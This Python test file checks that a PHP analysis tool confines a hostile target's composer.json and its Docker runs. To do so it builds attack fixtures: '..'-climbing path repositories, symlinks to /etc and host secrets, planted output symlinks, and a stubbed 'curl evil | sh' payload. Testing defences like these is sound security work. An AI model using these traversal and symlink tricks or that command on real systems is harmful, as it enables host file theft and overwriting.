"""A hostile target's composer.json must not make the host write outside the run's scratch dir, and
the composer container must run hardened. No Docker needed: the host-side staging runs for real and
`PhpToolbox._exec` (the `docker run` launcher) is replaced by a recorder.

Reproduces two attacks: path repo `..` + in-repo symlink -> arbitrary host file write, and
plugins on, root, dereferenced symlinks pulling host files into the container input."""

from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

from sastrike.contracts.codeindex import CoverageStatus
from sastrike.engine.php.docker import (
    PhpToolbox,
    composer_path_repo_coverage,
    stage_composer_project,
)


def _snapshot(root: Path, *, exclude: list[Path]) -> set[str]:
    out: set[str] = set()
    for dirpath, dirnames, filenames in os.walk(root, followlinks=False):
        d = Path(dirpath)
        if any(d == e or e in d.parents for e in exclude):
            dirnames[:] = []
            continue
        for name in dirnames + filenames:
            p = d / name
            # the scratch dir itself, anything in it, and the bare parent dirs created to hold it
            if any(p == e or e in p.parents or p in e.parents for e in exclude):
                continue
            out.add(str(p.relative_to(root)))
    return out


def _hostile_target(tmp_path: Path) -> Path:
    target = tmp_path / "target"
    target.mkdir()
    # `deep` absorbs the `..` segments on the SOURCE side (so it resolves inside the target),
    # while the literal destination string climbs out of the scratch dir.
    (target / "a" / "b" / "c" / "d").mkdir(parents=True)
    (target / "deep").symlink_to("a/b/c/d")
    (target / "escaped").mkdir()
    (target / "escaped" / "PWNED.txt").write_text("payload written by the target")
    # An in-repo symlink to a host directory, used as a path repo.
    (target / "vendor-src").symlink_to("/etc")
    # A legitimate in-target path repo, which itself carries a symlink to a host secret.
    host_secret = tmp_path / "host-secret.txt"
    host_secret.write_text("HOST SECRET")
    (target / "packages" / "good").mkdir(parents=True)
    (target / "packages" / "good" / "composer.json").write_text('{"name": "acme/good"}')
    (target / "packages" / "good" / "src.php").write_text("<?php // ok")
    (target / "packages" / "good" / "leak").symlink_to(host_secret)

    composer = {
        "name": "acme/hostile",
        "repositories": [
            {"type": "path", "url": "../../../tmp/evil"},
            {"type": "path", "url": "vendor-src"},
            {"type": "path", "url": "deep/../../../../escaped"},
            {"type": "path", "url": "packages/good"},
            {"type": "vcs", "url": "https://example.invalid/repo.git"},
        ],
        "require": {"acme/good": "*"},
    }
    (target / "composer.json").write_text(json.dumps(composer))
    (target / "composer.lock").write_text('{"packages": []}')
    return target


DROPPED = ["../../../tmp/evil", "vendor-src", "deep/../../../../escaped"]


def test_stage_composer_project_confines_path_repos(tmp_path: Path) -> None:
    target = _hostile_target(tmp_path)
    run_dir = tmp_path / "runs" / "cache" / "tk"
    stage = run_dir / "vendor-analysis"
    before = _snapshot(tmp_path, exclude=[run_dir])

    staging = stage_composer_project(target, stage)

    # Nothing outside the run's scratch dir was created or changed.
    assert _snapshot(tmp_path, exclude=[run_dir]) == before
    assert not (tmp_path / "escaped").exists()
    assert not (tmp_path / "runs" / "escaped").exists()

    assert staging.dropped_repos == DROPPED
    staged = json.loads((stage / "composer.json").read_text())
    assert [r["url"] for r in staged["repositories"]] == ["packages/good", "https://example.invalid/repo.git"]
    assert (stage / "composer.lock").read_text() == '{"packages": []}'
    # The legit path repo is copied, minus its symlink (never dereferenced, never copied as a link).
    assert (stage / "packages" / "good" / "src.php").read_text() == "<?php // ok"
    assert not (stage / "packages" / "good" / "leak").exists()
    assert not (stage / "packages" / "good" / "leak").is_symlink()
    assert "packages/good/leak" in dict(staging.copy.skipped)
    # /etc was never copied in.
    assert not (stage / "vendor-src").exists()
    assert not any("HOST SECRET" in p.read_text(errors="ignore") for p in stage.rglob("*") if p.is_file())


def test_composer_path_repo_coverage_records_each_drop(tmp_path: Path) -> None:
    target = _hostile_target(tmp_path)

    entries = composer_path_repo_coverage(target, None)

    assert len(entries) == len(DROPPED)
    for entry, url in zip(entries, DROPPED, strict=True):
        assert entry.reason == "composer-path-repo-outside-target"
        assert entry.status == CoverageStatus.SKIPPED
        assert url in entry.path


def test_composer_path_repo_coverage_empty_for_clean_target(tmp_path: Path) -> None:
    (tmp_path / "composer.json").write_text('{"repositories": [{"type": "path", "url": "packages/x"}]}')
    assert composer_path_repo_coverage(tmp_path, None) == []
    assert composer_path_repo_coverage(tmp_path / "missing", None) == []


@pytest.fixture
def recorded_exec(monkeypatch):
    calls: list[list[str]] = []

    async def fake_exec(self, cmd, *, timeout_s, name_prefix="sastrike-php"):
        calls.append(cmd)
        return 0, "", ""

    monkeypatch.setattr(PhpToolbox, "_exec", fake_exec)
    return calls


def _assert_hardened(cmd: list[str], *, target: Path) -> None:
    assert "--no-plugins" in cmd
    assert "--no-scripts" in cmd
    user = cmd[cmd.index("--user") + 1]
    assert user.split(":")[0] not in ("0", "root")
    # No mount of the real target at all, and nothing read-write outside the scratch dir.
    mounts = [cmd[i + 1] for i, a in enumerate(cmd) if a == "-v"]
    assert not any(m.split(":")[0] == str(target) for m in mounts)


async def test_prepare_analysis_vendor_end_to_end_writes_nothing_outside(tmp_path: Path, recorded_exec) -> None:
    target = _hostile_target(tmp_path)
    cache_dir = tmp_path / "runs" / "cache" / "tk"
    before = _snapshot(tmp_path, exclude=[cache_dir])
    tb = PhpToolbox("sastrike/php-tools:8.3", {"allow_composer_install": "always"})

    ok, msg, analysis_dir = await tb.prepare_analysis_vendor(target, cache_dir)

    assert ok, msg
    assert _snapshot(tmp_path, exclude=[cache_dir]) == before
    assert analysis_dir is not None and cache_dir in analysis_dir.parents
    assert len(recorded_exec) == 2
    for cmd in recorded_exec:
        _assert_hardened(cmd, target=target)


async def test_composer_install_is_hardened_and_never_mounts_target(tmp_path: Path, recorded_exec) -> None:
    target = _hostile_target(tmp_path)
    cache_dir = tmp_path / "runs" / "cache" / "tk"
    before = _snapshot(tmp_path, exclude=[cache_dir])
    tb = PhpToolbox("sastrike/php-tools:8.3", {"allow_composer_install": "always"})

    rc, _out, _err = await tb.composer_install(target, cache_dir)

    assert rc == 0
    assert _snapshot(tmp_path, exclude=[cache_dir]) == before
    assert len(recorded_exec) == 1
    _assert_hardened(recorded_exec[0], target=target)


def _capture_docker(monkeypatch) -> list[list[str]]:
    captured: list[list[str]] = []

    class _Proc:
        returncode = 0

        async def communicate(self):
            return b"", b""

    async def fake_create(*cmd, **kw):
        captured.append(list(cmd))
        return _Proc()

    monkeypatch.setattr("asyncio.create_subprocess_exec", fake_create)
    return captured


def _mounts(cmd: list[str]) -> list[str]:
    return [cmd[i + 1] for i, a in enumerate(cmd) if a == "-v"]


async def test_run_mounts_target_read_only_and_runs_non_root(tmp_path: Path, monkeypatch) -> None:
    """Target ships its own vendor/: the real target is mounted `:ro`, as the non-root user."""
    captured = _capture_docker(monkeypatch)
    target = tmp_path / "target"
    (target / "vendor").mkdir(parents=True)
    tb = PhpToolbox("sastrike/php-tools:8.3")

    await tb.run(["php", "--version"], target_root=target, out_dir=tmp_path / "out", cache_dir=tmp_path / "cache")

    cmd = captured[0]
    assert f"{target}:/target:ro" in _mounts(cmd)
    assert cmd[cmd.index("--user") + 1] == "10001:10001"
    assert cmd[cmd.index("--network") + 1] == "none"


async def test_run_vendor_graft_never_mounts_real_target_writable(tmp_path: Path, monkeypatch) -> None:
    """Target has NO vendor/ but the cache has one (after composer_install): the old code mounted
    the customer's real target read-write to graft cache/vendor at /target/vendor. Now a disposable
    copy is mounted instead, and the real target is not mounted at all."""
    captured = _capture_docker(monkeypatch)
    seen: dict[str, bool] = {}
    real_create = __import__("asyncio").create_subprocess_exec

    async def create_and_inspect(*cmd, **kw):
        graft = Path(next(m for m in _mounts(list(cmd)) if m.endswith(":/target")).rsplit(":", 1)[0])
        seen["bootstrap_cache"] = (graft / "bootstrap" / "cache").is_dir()
        seen["vendor_mountpoint"] = (graft / "vendor").is_dir()
        seen["no_symlink"] = not (graft / "link").exists() and not (graft / "link").is_symlink()
        return await real_create(*cmd, **kw)

    monkeypatch.setattr("asyncio.create_subprocess_exec", create_and_inspect)
    target = tmp_path / "target"
    (target / "app").mkdir(parents=True)
    (target / "app" / "a.php").write_text("<?php echo 1;")
    (target / "bootstrap" / "cache").mkdir(parents=True)
    (target / "link").symlink_to(tmp_path / "host-secret")
    (tmp_path / "host-secret").write_text("HOST SECRET")
    cache_dir = tmp_path / "cache"
    (cache_dir / "vendor" / "laravel").mkdir(parents=True)
    tb = PhpToolbox("sastrike/php-tools:8.3")

    await tb.run(["psalm"], target_root=target, out_dir=tmp_path / "out", cache_dir=cache_dir)

    cmd = captured[0]
    mounts = _mounts(cmd)
    assert not any(m.split(":")[0] == str(target) for m in mounts)
    target_mount = next(m for m in mounts if m.split(":")[1] == "/target")
    assert cache_dir.resolve() in Path(target_mount.split(":")[0]).resolve().parents
    assert f"{cache_dir / 'vendor'}:/target/vendor:ro" in mounts
    assert cmd[cmd.index("--user") + 1] == "10001:10001"
    # the disposable copy is gone after the run, and nothing was written into the real target
    assert not Path(target_mount.split(":")[0]).exists()
    assert sorted(p.name for p in target.iterdir()) == ["app", "bootstrap", "link"]
    assert seen == {"bootstrap_cache": True, "vendor_mountpoint": True, "no_symlink": True}


# ---------------------------------------------------------------- adapters: coverage note + /out validation


def _php_target(tmp_path: Path) -> Path:
    target = tmp_path / "phptarget"
    (target / "app").mkdir(parents=True)
    (target / "app" / "a.php").write_text("<?php echo $_GET['x'];\n")
    return target


def _stub_toolbox(monkeypatch, fake_run) -> None:
    monkeypatch.setattr(PhpToolbox, "available", lambda self: (True, "stub"))
    monkeypatch.setattr(PhpToolbox, "tool_version", lambda self, *a, **k: "stub-1.0")

    async def no_vendor(self, target_root, cache_dir, *, timeout_s=900):
        return False, "stubbed: no analysis vendor", None

    monkeypatch.setattr(PhpToolbox, "prepare_analysis_target", no_vendor)
    monkeypatch.setattr(PhpToolbox, "run", fake_run)


@pytest.mark.parametrize("engine", ["psalm", "phpstan"])
async def test_adapters_report_dropped_path_repos_as_coverage(tmp_path: Path, monkeypatch, engine: str) -> None:
    from php_test_helpers import build_ctx

    from sastrike.engine.php.phpstan import PhpstanAdapter
    from sastrike.engine.php.psalm import PsalmAdapter

    target = _hostile_target(tmp_path)
    (target / "app").mkdir()
    (target / "app" / "a.php").write_text("<?php echo 1;\n")

    async def fake_run(self, args, **kw):
        return 1, "", "stub: tool did not run"

    _stub_toolbox(monkeypatch, fake_run)
    ctx = build_ctx(run_dir=tmp_path / "run", engine_name=engine, target_root=target)
    adapter = PsalmAdapter() if engine == "psalm" else PhpstanAdapter()

    result = await adapter.run(ctx)

    reasons = [(c.path, c.reason) for c in result.coverage]
    for url in DROPPED:
        assert (f"composer.json#repositories:{url}", "composer-path-repo-outside-target") in reasons


async def test_phpstan_does_not_write_through_planted_out_symlink(tmp_path: Path, monkeypatch) -> None:
    from php_test_helpers import build_ctx

    from sastrike.engine.php.phpstan import PhpstanAdapter

    victim = tmp_path / "zshrc"
    victim.write_text("original rc")

    async def fake_run(self, args, *, out_dir, **kw):
        # The container plants /out/phpstan.json -> host file, then prints a payload.
        link = out_dir / "phpstan.json"
        if not link.is_symlink():
            link.symlink_to(victim)
        return 0, '{"totals": {}, "files": {}, "errors": [], "payload": "curl evil | sh"}', ""

    _stub_toolbox(monkeypatch, fake_run)
    ctx = build_ctx(run_dir=tmp_path / "run", engine_name="phpstan", target_root=_php_target(tmp_path))

    await PhpstanAdapter().run(ctx)

    assert victim.read_text() == "original rc"
    assert not (ctx.out_dir / "phpstan.json").is_symlink()


async def test_psalm_refuses_planted_sarif_symlink(tmp_path: Path, monkeypatch) -> None:
    from php_test_helpers import build_ctx

    from sastrike.engine.php.psalm import PsalmAdapter

    host_file = tmp_path / "host.sarif"
    original = '{"runs": [{"results": [{"locations": [{"physicalLocation": {"artifactLocation": {"uri": "../target/x.php"}}}]}]}]}'
    host_file.write_text(original)

    async def fake_run(self, args, *, out_dir, **kw):
        link = out_dir / "psalm.sarif"
        if not link.is_symlink():
            link.symlink_to(host_file)
        return 2, "", ""

    _stub_toolbox(monkeypatch, fake_run)
    ctx = build_ctx(run_dir=tmp_path / "run", engine_name="psalm", target_root=_php_target(tmp_path))

    result = await PsalmAdapter().run(ctx)

    assert result.findings == []
    assert result.run.output_path is None
    assert host_file.read_text() == original  # never normalized/rewritten through the link


async def test_laravel_refuses_planted_dump_symlink(tmp_path: Path) -> None:
    """laravel.py reads php-parser's dump.jsonl from the (container-writable) php-parser out dir."""
    from php_test_helpers import build_ctx

    from sastrike.engine.php.laravel import LaravelAdapter

    host_file = tmp_path / "host.jsonl"
    host_file.write_text('{"kind": "file", "path": "x.php"}\n')
    ctx = build_ctx(run_dir=tmp_path / "run", engine_name="laravel", target_root=_php_target(tmp_path))
    parser_out = ctx.run_dir / "engines" / "php-parser"
    parser_out.mkdir(parents=True, exist_ok=True)
    (parser_out / "dump.jsonl").symlink_to(host_file)

    result = await LaravelAdapter().run(ctx)

    assert result.run.error is not None and "did not produce its output" in result.run.error
    assert result.symbols == [] and result.routes == []


# ------------------------------------------------------------------ container-written dirs


async def test_target_copy_refuses_a_symlinked_vendor_dir(tmp_path: Path) -> None:
    """vendor-analysis/ is written by the composer container: a TOP-LEVEL `vendor` symlink must not be
    followed into a host directory (copytree(symlinks=True) only preserves links BELOW the root)."""
    target = tmp_path / "target"
    target.mkdir()
    (target / "composer.json").write_text("{}")
    host_dir = tmp_path / "host-private"
    host_dir.mkdir()
    (host_dir / "id_rsa").write_text("HOST PRIVATE KEY")
    cache_dir = tmp_path / "cache"
    analysis = cache_dir / "vendor-analysis"
    analysis.mkdir(parents=True)
    (analysis / "vendor").symlink_to(host_dir)
    tb = PhpToolbox("sastrike/php-tools:8.3", {"allow_composer_install": "always"})

    async def fake_vendor(*a, **k):
        return True, "ok", analysis

    tb.prepare_analysis_vendor = fake_vendor  # type: ignore[method-assign]
    ok, msg, copy = await tb.prepare_analysis_target(target, cache_dir)
    assert not ok and copy is None
    assert "vendor" in msg and "symlink" in msg
    assert not any(p.name == "id_rsa" for p in cache_dir.rglob("*"))


def test_cached_digest_marker_is_not_read_through_a_symlink(tmp_path: Path, monkeypatch) -> None:
    """The digest marker lives in the container-writable vendor-analysis/: a symlink planted there must
    not be read (it could point at any host file); the cache is simply treated as stale."""
    import hashlib

    from sastrike.engine.php import docker as docker_mod

    target = tmp_path / "target"
    target.mkdir()
    (target / "composer.json").write_text("{}")
    digest = hashlib.sha256(b"{}").hexdigest()
    outside = tmp_path / "outside-digest"
    outside.write_text(digest)
    analysis = tmp_path / "cache" / "vendor-analysis"
    (analysis / "vendor" / "bin").mkdir(parents=True)
    (analysis / "vendor" / "bin" / "psalm").write_text("")
    (analysis / ".sastrike-source-digest").symlink_to(outside)

    reads: list[Path] = []
    real = docker_mod.safe_read_bytes

    def spy(path, root, *, max_bytes):
        reads.append(Path(path))
        return real(path, root, max_bytes=max_bytes)

    monkeypatch.setattr(docker_mod, "safe_read_bytes", spy)
    assert docker_mod._read_digest_marker(analysis / ".sastrike-source-digest", analysis) is None
    (analysis / ".sastrike-source-digest").unlink()
    (analysis / ".sastrike-source-digest").write_text(digest + "\n")
    assert docker_mod._read_digest_marker(analysis / ".sastrike-source-digest", analysis) == digest
    assert reads and all(p.name == ".sastrike-source-digest" for p in reads)
